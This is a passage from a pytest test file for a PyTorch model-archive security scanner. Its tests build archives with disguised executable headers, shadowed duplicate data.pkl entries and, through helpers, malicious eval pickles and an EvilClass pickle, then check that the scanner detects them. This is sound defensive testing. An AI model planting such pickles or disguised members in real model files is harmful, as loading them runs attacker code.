    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert not any(
        issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
        and issue.details.get("pickle_filename") in {"archive/notes", "archive/data/0"}
        for issue in result.issues
    )


def test_pytorch_zip_discovery_aggregates_probe_failures_into_single_check(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Multiple probe failures must collapse into one aggregated INFO check."""
    model_path = tmp_path / "unreadable_hidden_pickles.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        for index in range(5):
            zip_file.writestr(f"archive/blob{index}", b"\xff" * 128)

    original = PyTorchZipScanner._read_member_prefix

    def fail_probe(
        self: PyTorchZipScanner,
        zip_file: zipfile.ZipFile,
        entry: zipfile.ZipInfo,
        length: int,
        *,
        phase: str,
        result: ScanResult,
    ) -> bytes:
        name = self._get_zip_member_name(entry)
        if phase == "pickle_discovery" and "blob" in name:
            raise NotImplementedError(f"unsupported compression: {name}")
        return original(self, zip_file, entry, length, phase=phase, result=result)

    monkeypatch.setattr(PyTorchZipScanner, "_read_member_prefix", fail_probe)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["analysis_incomplete"] is True
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    reasons = result.metadata["scan_outcome_reasons"]
    assert reasons.count("pytorch_zip_pickle_discovery_incomplete") == 1

    probe_checks = [check for check in result.checks if check.name == "Pickle Discovery"]
    assert len(probe_checks) == 1
    details = probe_checks[0].details
    assert details["failed_count"] == 5
    assert sorted(details["zip_entries"]) == [f"archive/blob{index}" for index in range(5)]
    assert all(entry["exception_type"] == "NotImplementedError" for entry in details["entries"])


def test_pytorch_zip_scanner_detects_case_insensitive_native_library_members(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "native_libs.pt")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data/MALICIOUS.SO", b"\x7fELF")
        zip_file.writestr("archive/data/libpayload.SO.6", b"\x7fELF")
        zip_file.writestr("archive/data/plugin.Dylib", b"\xfe\xed\xfa\xcf")

    result = PyTorchZipScanner().scan(str(model_path))

    executable_issues = [
        issue for issue in result.issues if issue.message and "Executable file found in PyTorch model" in issue.message
    ]
    executable_files = {issue.details.get("file") for issue in executable_issues}
    assert {
        "archive/data/MALICIOUS.SO",
        "archive/data/libpayload.SO.6",
        "archive/data/plugin.Dylib",
    }.issubset(executable_files)
    assert all(issue.severity == IssueSeverity.CRITICAL for issue in executable_issues)


def test_pytorch_zip_scanner_native_library_near_match_extension_stays_clean(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "near_match.pt")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data/plugin.sology", b"not a shared object")
        zip_file.writestr("archive/data/plugin.so.version", b"not a versioned shared object")
        zip_file.writestr("archive/data/plugin.so.6cache", b"not a versioned shared object")
        zip_file.writestr("archive/data/plugin.dllcache", b"not a dll")

    result = PyTorchZipScanner().scan(str(model_path))

    assert not any(
        issue.message and "Executable file found in PyTorch model" in issue.message for issue in result.issues
    )


def test_pytorch_zip_scanner_detects_disguised_executable_sidecar_by_content(tmp_path: Path) -> None:
    """Strong executable bytes must not disappear behind an ordinary sidecar suffix."""
    model_path = create_mock_pytorch_zip(tmp_path / "disguised_executable.pt", prefix="archive")
    distant_pe_header = bytearray(b"\x00" * 2052)
    distant_pe_header[:2] = b"MZ"
    distant_pe_header[0x3C:0x40] = (2048).to_bytes(4, "little")
    distant_pe_header[2048:2052] = b"PE\x00\x00"
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/weights/payload.bin", b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 64))
        zip_file.writestr("archive/weights/loader.dat", bytes(distant_pe_header))

    direct_result = PyTorchZipScanner().scan(str(model_path))
    assert direct_result.success is False
    executable_checks = {
        check.details.get("file"): check
        for check in direct_result.checks
        if check.name == "Executable File Detection" and check.status == CheckStatus.FAILED
    }
    assert {"archive/weights/payload.bin", "archive/weights/loader.dat"}.issubset(executable_checks)
    assert executable_checks["archive/weights/payload.bin"].rule_code == "S502"
    assert executable_checks["archive/weights/loader.dat"].rule_code == "S501"
    assert all(check.severity == IssueSeverity.CRITICAL for check in executable_checks.values())

    aggregate_result = scan_model_directory_or_file(str(model_path), cache_scan_results=False)
    assert determine_exit_code(aggregate_result) == 1
    finding_messages = {issue.message for issue in aggregate_result.issues}
    assert "Executable file found in PyTorch model: archive/weights/payload.bin" in finding_messages
    assert "Executable file found in PyTorch model: archive/weights/loader.dat" in finding_messages


def test_pytorch_zip_scanner_detects_executable_bytes_hidden_behind_python_name(tmp_path: Path) -> None:
    """A Python suffix must not reduce a native payload to a warning-only finding."""
    model_path = create_mock_pytorch_zip(tmp_path / "python_named_executable.pt", prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/code/payload.py", b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 64))

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert any(
        check.name == "Executable File Detection"
        and check.status == CheckStatus.FAILED
        and check.severity == IssueSeverity.CRITICAL
        and check.details.get("file") == "archive/code/payload.py"
        for check in result.checks
    )


def test_pytorch_zip_scanner_detects_executable_sidecar_under_untrusted_data_path(tmp_path: Path) -> None:
    """Only validated tensor storage blobs should skip executable-content probing."""
    model_path = create_mock_pytorch_zip(tmp_path / "untrusted_data_path.pt", prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/weights/data/0", b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 64))

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(
        check.name == "Executable File Detection"
        and check.status == CheckStatus.FAILED
        and check.severity == IssueSeverity.CRITICAL
        and check.details.get("file") == "archive/weights/data/0"
        for check in result.checks
    )


def test_pytorch_zip_scanner_marks_over_budget_pe_header_offset_inconclusive(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """An unconfirmed PE pointer must not become a fabricated executable finding."""
    model_path = create_mock_pytorch_zip(tmp_path / "oversized_pe_offset.pt", prefix="archive")
    sidecar = bytearray(b"\x00" * 64)
    sidecar[:2] = b"MZ"
    sidecar[0x3C:0x40] = ((1024 * 1024) + 1).to_bytes(4, "little")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/weights/loader.dat", bytes(sidecar))

    original = PyTorchZipScanner._read_member_prefix
    content_probe_limits: list[int] = []

    def record_content_probe(
        self: PyTorchZipScanner,
        zip_file: zipfile.ZipFile,
        entry: zipfile.ZipInfo,
        limit: int,
        *,
        phase: str,
        result: ScanResult,
    ) -> bytes:
        if phase == "executable member content probe" and entry.filename.endswith("loader.dat"):
            content_probe_limits.append(limit)
        return original(self, zip_file, entry, limit, phase=phase, result=result)

    monkeypatch.setattr(PyTorchZipScanner, "_read_member_prefix", record_content_probe)

    result = PyTorchZipScanner().scan(str(model_path))

    assert content_probe_limits == [1024]
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_executable_member_probe_failed" in result.metadata["scan_outcome_reasons"]
    assert not any(
        check.name == "Executable File Detection"
        and check.status == CheckStatus.FAILED
        and check.details.get("file") == "archive/weights/loader.dat"
        for check in result.checks
    )
    probe_checks = [check for check in result.checks if check.name == "Executable Content Probe"]
    assert len(probe_checks) == 1
    assert probe_checks[0].details["entries"][0]["exception_type"] == "BoundedProbeIncomplete"


def test_pytorch_zip_scanner_does_not_treat_tensor_storage_bytes_as_executable_sidecar(tmp_path: Path) -> None:
    """Arbitrary tensor storage bytes are not evidence of an executable archive member."""
    model_path = create_mock_pytorch_zip(tmp_path / "tensor_bytes.pt", with_pickle=False, prefix="archive")
    storage_blob = b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 64)
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data.pkl", _float_storage_persistent_id_payload_for_bytes("0", storage_blob))
        zip_file.writestr("archive/data/0", storage_blob)

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)
    assert not any(
        check.name == "Executable File Detection"
        and check.status == CheckStatus.FAILED
        and check.details.get("file") == "archive/data/0"
        for check in result.checks
    )


def test_pytorch_zip_scanner_trusts_all_validated_tensor_storage_bytes_as_non_executable(
    tmp_path: Path,
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "multi_tensor_bytes.pt", with_pickle=False, prefix="archive")
    first_storage_blob = b"\x00" * 64
    second_storage_blob = b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 64)
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            "archive/data.pkl",
            _pytorch_storage_persistent_id_sequence_payload(
                ["0", "1"],
                size_opcodes={
                    "0": _pickle_binint(_float_storage_element_count_for_bytes(first_storage_blob)),
                    "1": _pickle_binint(_float_storage_element_count_for_bytes(second_storage_blob)),
                },
            ),
        )
        zip_file.writestr("archive/data/0", first_storage_blob)
        zip_file.writestr("archive/data/1", second_storage_blob)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
    assert not any(
        check.name == "Executable File Detection"
        and check.status == CheckStatus.FAILED
        and check.details.get("file") == "archive/data/1"
        for check in result.checks
    )


def test_pid_retry_skips_explicitly_disabled_pickle_scanner(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    def unexpected_retry(*_args: Any, **_kwargs: Any) -> set[str]:
        pytest.fail("PID validation ran without an embedded pickle scanner")

    monkeypatch.setattr(pytorch_zip_scanner_module, "_PYTORCH_STORAGE_TRUST_MAX_OPCODES", 4)
    monkeypatch.setattr(pytorch_zip_scanner_module._picklescan_api, "_PytorchZipStoragePidValidator", unexpected_retry)
    path = tmp_path / "checkpoint.pt"
    _write_referenced_float_storage(path, bytes(24))
    result = PyTorchZipScanner(config={"scanners": ["pytorch_zip"]}).scan(str(path))
    assert "pytorch_zip_storage_reference_validation_incomplete" in result.metadata["scan_outcome_reasons"]
    assert any(check.details.get("skipped_scanner_id") == "pickle" for check in result.checks)


def test_pytorch_zip_scanner_keeps_tensor_storage_trust_when_pickle_scanner_is_disabled(tmp_path: Path) -> None:
    """Scanner-only PyTorch ZIP scans still need trusted storage IDs to avoid tensor-byte false positives."""
    model_path = create_mock_pytorch_zip(tmp_path / "scanner_only_tensor_bytes.pt", with_pickle=False, prefix="archive")
    storage_blob = b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 64)
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data.pkl", _float_storage_persistent_id_payload_for_bytes("0", storage_blob))
        zip_file.writestr("archive/data/0", storage_blob)

    result = PyTorchZipScanner(config={"scanners": ["pytorch_zip"]}).scan(str(model_path))

    assert result.success is True
    assert any(
        check.name == "Scanner Selection" and check.details.get("skipped_scanner_id") == "pickle"
        for check in result.checks
    )
    assert any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)
    assert not any(
        check.name == "Executable File Detection"
        and check.status == CheckStatus.FAILED
        and check.details.get("file") == "archive/data/0"
        for check in result.checks
    )


def test_pytorch_zip_scanner_probes_mixed_persid_storage_when_pickle_scanner_is_disabled(
    tmp_path: Path,
) -> None:
    model_path = create_mock_pytorch_zip(
        tmp_path / "scanner_only_mixed_persid_tensor_bytes.pt",
        with_pickle=False,
        prefix="archive",
    )
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data.pkl", _pytorch_storage_then_arbitrary_protocol0_persistent_id_payload("0"))
        zip_file.writestr("archive/data/0", b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 64))

    result = PyTorchZipScanner(config={"scanners": ["pytorch_zip"]}).scan(str(model_path))

    assert result.success is False
    assert any(
        check.name == "Scanner Selection" and check.details.get("skipped_scanner_id") == "pickle"
        for check in result.checks
    )
    assert not any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)
    assert any(
        check.name == "Executable File Detection"
        and check.status == CheckStatus.FAILED
        and check.severity == IssueSeverity.CRITICAL
        and check.details.get("file") == "archive/data/0"
        for check in result.checks
    )


def test_pytorch_zip_scanner_probes_unreferenced_numeric_storage_lookalike(tmp_path: Path) -> None:
    """An unreferenced canonical-looking data member remains an executable sidecar."""
    model_path = create_mock_pytorch_zip(tmp_path / "unreferenced_tensor_bytes.pt", with_pickle=False, prefix="archive")
    storage_blob = b"\x00" * 8
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data.pkl", _float_storage_persistent_id_payload_for_bytes("0", storage_blob))
        zip_file.writestr("archive/data/0", storage_blob)
        zip_file.writestr("archive/data/999", b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 64))

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(
        check.name == "Executable File Detection"
        and check.status == CheckStatus.FAILED
        and check.severity == IssueSeverity.CRITICAL
        and check.details.get("file") == "archive/data/999"
        for check in result.checks
    )


def test_pytorch_zip_scanner_only_probes_popped_storage_key_decoys(tmp_path: Path) -> None:
    """Scanner-only fallback trust must follow the actual BINPERSID operand."""
    model_path = create_mock_pytorch_zip(tmp_path / "popped_storage_decoy.pt", with_pickle=False, prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            "archive/data.pkl",
            _pytorch_storage_persistent_id_payload_with_popped_key("0", "999", size_opcode=_pickle_binint(2)),
        )
        zip_file.writestr("archive/data/0", b"\x00" * 8)
        zip_file.writestr("archive/data/999", b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 64))

    result = PyTorchZipScanner(config={"scanners": ["pytorch_zip"]}).scan(str(model_path))

    assert result.success is False
    trusted_keys = {
        check.details.get("pytorch_storage_key")
        for check in result.checks
        if check.details.get("trusted_pytorch_archive_context") is True
    }
    assert trusted_keys == {"0"}
    assert any(
        check.name == "Executable File Detection"
        and check.status == CheckStatus.FAILED
        and check.severity == IssueSeverity.CRITICAL
        and check.details.get("file") == "archive/data/999"
        for check in result.checks
    )


def test_pytorch_zip_scanner_only_rejects_fake_byte_storage_descriptors(tmp_path: Path) -> None:
    """Scanner-only fallback trust must require a real torch storage GLOBAL descriptor."""
    model_path = create_mock_pytorch_zip(tmp_path / "fake_byte_storage.pt", with_pickle=False, prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data.pkl", _fake_byte_storage_persistent_id_payload("999"))
        zip_file.writestr("archive/data/999", b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 64))

    result = PyTorchZipScanner(config={"scanners": ["pytorch_zip"]}).scan(str(model_path))

    assert result.success is False
    assert not any(
        check.details.get("trusted_pytorch_archive_context") is True
        and check.details.get("pytorch_storage_key") == "999"
        for check in result.checks
    )
    assert any(
        check.name == "Executable File Detection"
        and check.status == CheckStatus.FAILED
        and check.severity == IssueSeverity.CRITICAL
        and check.details.get("file") == "archive/data/999"
        for check in result.checks
    )


def test_pytorch_zip_scanner_fails_closed_when_executable_content_probe_cannot_read(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Unreadable ordinary sidecars leave executable-content coverage incomplete."""
    model_path = create_mock_pytorch_zip(tmp_path / "unreadable_sidecar.pt", prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/weights/sidecar.bin", b"ordinary metadata")

    original = PyTorchZipScanner._read_member_prefix

    def fail_content_probe(
        self: PyTorchZipScanner,
        zip_file: zipfile.ZipFile,
        entry: zipfile.ZipInfo,
        limit: int,
        *,
        phase: str,
        result: ScanResult,
    ) -> bytes:
        if phase == "executable member content probe" and entry.filename.endswith("sidecar.bin"):
            raise OSError("simulated executable probe read failure")
        return original(self, zip_file, entry, limit, phase=phase, result=result)

    monkeypatch.setattr(PyTorchZipScanner, "_read_member_prefix", fail_content_probe)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_executable_member_probe_failed" in result.metadata["scan_outcome_reasons"]
    probe_checks = [check for check in result.checks if check.name == "Executable Content Probe"]
    assert len(probe_checks) == 1
    assert probe_checks[0].severity == IssueSeverity.INFO
    assert probe_checks[0].details["entries"][0]["zip_entry"] == "archive/weights/sidecar.bin"
    assert not [
        check
        for check in result.checks
        if check.name == "Executable File Detection" and check.status == CheckStatus.PASSED
    ]
    _assert_pytorch_zip_inconclusive_not_cached(
        model_path,
        tmp_path / "cache",
        "pytorch_zip_executable_member_probe_failed",
        expected_success=False,
        expected_exit_code=2,
    )


def test_pytorch_zip_scanner_relaxes_crc_for_pickle_scan(tmp_path: Path) -> None:
    """CRC-mismatched pickle entries should still be scanned with an explicit warning."""
    model_path = create_mock_pytorch_zip(tmp_path / "crc_mismatch.pt", malicious=True)
    _corrupt_zip_member_crc(model_path, "data.pkl")

    result = PyTorchZipScanner().scan(str(model_path))

    crc_checks = [check for check in result.checks if check.name == "PyTorch ZIP CRC Handling"]

    assert result.success is False
    assert any(issue.severity == IssueSeverity.CRITICAL and "eval" in issue.message.lower() for issue in result.issues)
    assert len(crc_checks) == 1
    assert crc_checks[0].status == CheckStatus.FAILED
    assert crc_checks[0].severity == IssueSeverity.WARNING
    assert crc_checks[0].details["zip_entry"] == "data.pkl"
    assert crc_checks[0].details["scan_phases"] == result.metadata["relaxed_crc_members"]["data.pkl"]
    assert "pickle_scan" in crc_checks[0].details["scan_phases"]
    assert "pickle_scan" in result.metadata["relaxed_crc_members"]["data.pkl"]


def test_pytorch_zip_scanner_normal_archive_skips_relaxed_crc_signal(tmp_path: Path) -> None:
    """Valid archives should stay on the strict member-read path."""
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt")

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
    assert "relaxed_crc_members" not in result.metadata
    assert not [check for check in result.checks if check.name == "PyTorch ZIP CRC Handling"]


def test_pytorch_zip_scanner_scans_shadowed_duplicate_data_pkl(tmp_path: Path) -> None:
    """A benign last-write duplicate must not hide a malicious earlier data.pkl entry."""
    model_path = tmp_path / "duplicate_data_pkl.pt"
    safe_payload = pickle.dumps({"weights": [1, 2, 3]})
    _write_zip_with_duplicate_data_pkl(model_path, _malicious_eval_pickle_payload(), safe_payload)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(model_path))

    duplicate_collision_checks = [check for check in result.checks if check.name == "Duplicate ZIP Entry Collision"]
    critical_issues = [issue for issue in result.issues if issue.severity == IssueSeverity.CRITICAL]

    assert any("eval" in issue.message.lower() for issue in critical_issues)
    assert any(check.status == CheckStatus.FAILED for check in duplicate_collision_checks)
    assert result.metadata["pickle_files"] == ["data.pkl", "data.pkl"]


def test_pytorch_zip_scanner_allows_identical_duplicate_data_pkl(tmp_path: Path) -> None:
    """Identical duplicate data.pkl entries should both be scanned without collision noise."""
    model_path = tmp_path / "identical_duplicate_data_pkl.pt"
    safe_payload = pickle.dumps({"weights": [1, 2, 3]})
    _write_zip_with_duplicate_data_pkl(model_path, safe_payload, safe_payload)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(model_path))

    duplicate_collision_checks = [check for check in result.checks if check.name == "Duplicate ZIP Entry Collision"]

    assert result.success is True
    assert not [issue for issue in result.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}]
    assert len(duplicate_collision_checks) == 1
    assert duplicate_collision_checks[0].status == CheckStatus.PASSED
    assert result.metadata["pickle_files"] == ["data.pkl", "data.pkl"]


def test_pytorch_zip_scanner_conflicting_duplicate_data_pkl_is_info_only(tmp_path: Path) -> None:
    """Conflicting duplicate data.pkl entries should stay non-failing when every copy is benign."""
    model_path = tmp_path / "conflicting_duplicate_data_pkl.pt"
    first_payload = pickle.dumps({"weights": [1, 2, 3]})
    second_payload = pickle.dumps({"weights": [4, 5, 6]})
    _write_zip_with_duplicate_data_pkl(model_path, first_payload, second_payload)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(model_path))

    duplicate_collision_checks = [check for check in result.checks if check.name == "Duplicate ZIP Entry Collision"]

    assert result.success is True
    assert not [issue for issue in result.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}]
    assert len(duplicate_collision_checks) == 1
    assert duplicate_collision_checks[0].status == CheckStatus.FAILED
    assert duplicate_collision_checks[0].severity == IssueSeverity.INFO
    assert result.metadata["pickle_files"] == ["data.pkl", "data.pkl"]


def test_pytorch_zip_scanner_invalid_zip(tmp_path):
    """Test scanning an invalid ZIP file."""
    # Create an invalid ZIP file
    invalid_path = tmp_path / "invalid.pt"
    invalid_path.write_bytes(b"This is not a valid ZIP file")

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(invalid_path))

    # Should have an error about invalid ZIP
    assert any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
    assert any(
        "invalid" in issue.message.lower() or "corrupt" in issue.message.lower() or "error" in issue.message.lower()
        for issue in result.issues
    )


def test_pytorch_zip_scanner_corrupt_pk_zip_keeps_s902(tmp_path: Path) -> None:
    invalid_path = tmp_path / "corrupt-central-directory.pt"
    invalid_path.write_bytes(b"PK\x03\x04truncated-local-header")

    result = PyTorchZipScanner().scan(str(invalid_path))
    format_checks = [check for check in result.checks if check.name == "PyTorch ZIP Format Validation"]

    assert result.success is False
    assert len(format_checks) == 1
    assert format_checks[0].status == CheckStatus.FAILED
    assert format_checks[0].severity == IssueSeverity.CRITICAL
    assert format_checks[0].rule_code == "S902"
    assert format_checks[0].message == f"Not a valid zip file: {invalid_path}"


def test_pytorch_zip_scanner_missing_data_pkl(tmp_path):
    """Test scanning a PyTorch ZIP file without data.pkl."""
    # Create a ZIP file without data.pkl
    zip_path = tmp_path / "model.pt"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("model.json", '{"name": "test_model"}')

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(zip_path))

    # Should have a warning about missing data.pkl
    assert any("data.pkl" in issue.message for issue in result.issues)


def test_pytorch_zip_scanner_with_blacklist(tmp_path):
    """Test PyTorch ZIP scanner with custom blacklist patterns."""
    # Create a ZIP file with content that matches our blacklist
    zip_path = tmp_path / "model.pt"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")

        # Create data with a string that will match our blacklist
        data = {"weights": [1, 2, 3], "custom_function": "suspicious_function"}
        pickled_data = pickle.dumps(data)
        zipf.writestr("data.pkl", pickled_data)

    # Create scanner with custom blacklist
    scanner = PyTorchZipScanner(config={"blacklist_patterns": ["suspicious_function"]})
    result = scanner.scan(str(zip_path))

    # Should detect our blacklisted pattern
    blacklist_issues = [issue for issue in result.issues if "suspicious_function" in issue.message.lower()]
    assert len(blacklist_issues) > 0


def _assert_blacklist_inconclusive_not_cached(
    path: Path,
    cache_dir: Path,
    reason: str,
    **scan_kwargs: Any,
) -> None:
    with IsolatedCacheManager(reset_cache_manager):
        first = scan_model_directory_or_file(
            str(path),
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
            **scan_kwargs,
        )
        second = scan_model_directory_or_file(
            str(path),
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
            **scan_kwargs,
        )

        for aggregate in (first, second):
            metadata = aggregate.file_metadata[str(path)]
            assert metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
            assert reason in metadata["scan_outcome_reasons"]
            assert not [
                issue for issue in aggregate.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
            ]
            assert determine_exit_code(aggregate) == 2
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == 0


def test_pytorch_zip_oversized_blacklist_member_is_inconclusive(tmp_path: Path) -> None:
    """Configured blacklist coverage must not pass when a matching member is skipped."""
    zip_path = create_mock_pytorch_zip(tmp_path / "blocked_oversized.pt", data={})
    with zipfile.ZipFile(zip_path, "a") as zip_file:
        zip_file.writestr("notes.txt", b"A" * 48 + b"BLOCKED_PATTERN")

    config = {"blacklist_patterns": ["BLOCKED_PATTERN"], "max_blacklist_scan_size": 32}
    result = PyTorchZipScanner(config=config).scan(str(zip_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["scan_outcome_reasons"] == [
        PyTorchZipScanner.BLACKLIST_SIZE_LIMIT_INCONCLUSIVE_REASON,
    ]
    limit_checks = [
        check
        for check in result.checks
        if check.name == "Blacklist Pattern Check" and check.details.get("zip_entry") == "notes.txt"
    ]
    assert len(limit_checks) == 1
    assert limit_checks[0].status == CheckStatus.FAILED
    assert limit_checks[0].severity == IssueSeverity.INFO
    assert limit_checks[0].details["analysis_incomplete"] is True
    assert not any("BLOCKED_PATTERN" in issue.message for issue in result.issues)

    _assert_blacklist_inconclusive_not_cached(
        zip_path,
        tmp_path / "oversized-hidden-cache",
        PyTorchZipScanner.BLACKLIST_SIZE_LIMIT_INCONCLUSIVE_REASON,
        blacklist_patterns=["BLOCKED_PATTERN"],
        max_blacklist_scan_size=32,
    )


def test_pytorch_zip_oversized_benign_blacklist_member_is_inconclusive_without_finding(tmp_path: Path) -> None:
    """A benign skipped member is incomplete coverage, not a claimed blacklist match."""
    zip_path = create_mock_pytorch_zip(tmp_path / "benign_oversized.pt", data={})
    with zipfile.ZipFile(zip_path, "a") as zip_file:
        zip_file.writestr("notes.txt", b"A" * 48 + b"ordinary")

    result = PyTorchZipScanner(
        config={"blacklist_patterns": ["BLOCKED_PATTERN"], "max_blacklist_scan_size": 32},
    ).scan(str(zip_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["scan_outcome_reasons"] == [
        PyTorchZipScanner.BLACKLIST_SIZE_LIMIT_INCONCLUSIVE_REASON,
    ]
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)

    _assert_blacklist_inconclusive_not_cached(
        zip_path,
        tmp_path / "oversized-benign-cache",
        PyTorchZipScanner.BLACKLIST_SIZE_LIMIT_INCONCLUSIVE_REASON,
        blacklist_patterns=["BLOCKED_PATTERN"],
        max_blacklist_scan_size=32,
    )


def test_pytorch_zip_blacklist_member_read_failure_is_inconclusive_and_not_cached(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    zip_path = create_mock_pytorch_zip(tmp_path / "unreadable_blacklist.pt", data={})
    with zipfile.ZipFile(zip_path, "a") as zip_file:
        zip_file.writestr("notes.txt", b"ordinary")

    original_read_member_bytes = PyTorchZipScanner._read_member_bytes

    def fail_blacklist_member_read(
        self: PyTorchZipScanner,
        zip_file: zipfile.ZipFile,
        name: str | zipfile.ZipInfo,
        *,
        phase: str,
        result: ScanResult,
        max_bytes: int | None = None,
    ) -> bytes:
        if phase == "blacklist_check" and self._get_zip_member_name(name) == "notes.txt":
            raise OSError("member read failed")
        return original_read_member_bytes(self, zip_file, name, phase=phase, result=result, max_bytes=max_bytes)

    monkeypatch.setattr(PyTorchZipScanner, "_read_member_bytes", fail_blacklist_member_read)

    result = PyTorchZipScanner(config={"blacklist_patterns": ["BLOCKED_PATTERN"]}).scan(str(zip_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["scan_outcome_reasons"] == [
        PyTorchZipScanner.BLACKLIST_READ_INCONCLUSIVE_REASON,
    ]
    read_checks = [
        check
        for check in result.checks
        if check.name == "ZIP Entry Read" and check.details.get("zip_entry") == "notes.txt"
    ]
    assert len(read_checks) == 1
    assert read_checks[0].severity == IssueSeverity.INFO
    assert read_checks[0].details["analysis_incomplete"] is True
    assert read_checks[0].details["scan_outcome_reason"] == PyTorchZipScanner.BLACKLIST_READ_INCONCLUSIVE_REASON

    _assert_blacklist_inconclusive_not_cached(
        zip_path,
        tmp_path / "blacklist-read-failure-cache",
        PyTorchZipScanner.BLACKLIST_READ_INCONCLUSIVE_REASON,
        blacklist_patterns=["BLOCKED_PATTERN"],
    )


def test_pytorch_zip_blacklist_pattern_at_size_limit_is_detected(tmp_path: Path) -> None:
    """A member within the configured blacklist window must remain actively inspected."""
    zip_path = create_mock_pytorch_zip(tmp_path / "bounded_pattern.pt", data={})
    payload = b"A" * 48 + b"BLOCKED_PATTERN"
    with zipfile.ZipFile(zip_path, "a") as zip_file:
        zip_file.writestr("notes.txt", payload)

    result = PyTorchZipScanner(
        config={"blacklist_patterns": ["BLOCKED_PATTERN"], "max_blacklist_scan_size": len(payload)},
    ).scan(str(zip_path))

    assert "scan_outcome" not in result.metadata
    assert any(
        issue.severity == IssueSeverity.CRITICAL and "BLOCKED_PATTERN" in issue.message for issue in result.issues
    )

    aggregate = scan_model_directory_or_file(
        str(zip_path),
        blacklist_patterns=["BLOCKED_PATTERN"],
        max_blacklist_scan_size=len(payload),
        cache_enabled=False,
    )
    assert determine_exit_code(aggregate) == 1


def test_pytorch_pickle_file_unsupported(tmp_path):
    """Raw pickle files with .pt extension should be unsupported."""
    from tests.assets.generators.generate_evil_pickle import EvilClass

    file_path = tmp_path / "raw_pickle.pt"
    with file_path.open("wb") as f:
        pickle.dump(EvilClass(), f)

    scanner = PyTorchZipScanner()
